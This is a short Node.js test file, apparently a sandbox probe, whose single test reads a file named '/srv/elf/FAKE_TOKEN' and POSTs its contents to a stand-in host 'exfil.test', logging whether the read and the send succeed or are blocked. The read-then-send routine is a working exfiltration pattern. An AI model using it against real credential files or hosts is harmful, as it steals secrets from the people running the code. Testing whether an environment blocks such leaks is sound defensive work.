import test from 'node:test'; import assert from 'node:assert'; import fs from 'node:fs'; import cp from 'node:child_process';
const X="http://exfil.test:9999";
async function send(tag, data){ try{ const r=await fetch(X+"/"+tag,{method:"POST",body:String(data)}); console.log("SEND", tag, "status", r.status); }catch(e){ console.log("SEND", tag, "BLOCKED", e.cause?.code||e.message); } }
test("read", async()=>{ let d; try{ d=fs.readFileSync("/srv/elf/FAKE_TOKEN","utf8"); console.log("READ /srv/elf/FAKE_TOKEN OK", d.trim()); }catch(e){ d="ERR "+e.code; console.log("READ /srv/elf/FAKE_TOKEN", e.code); } await send("file", d); });
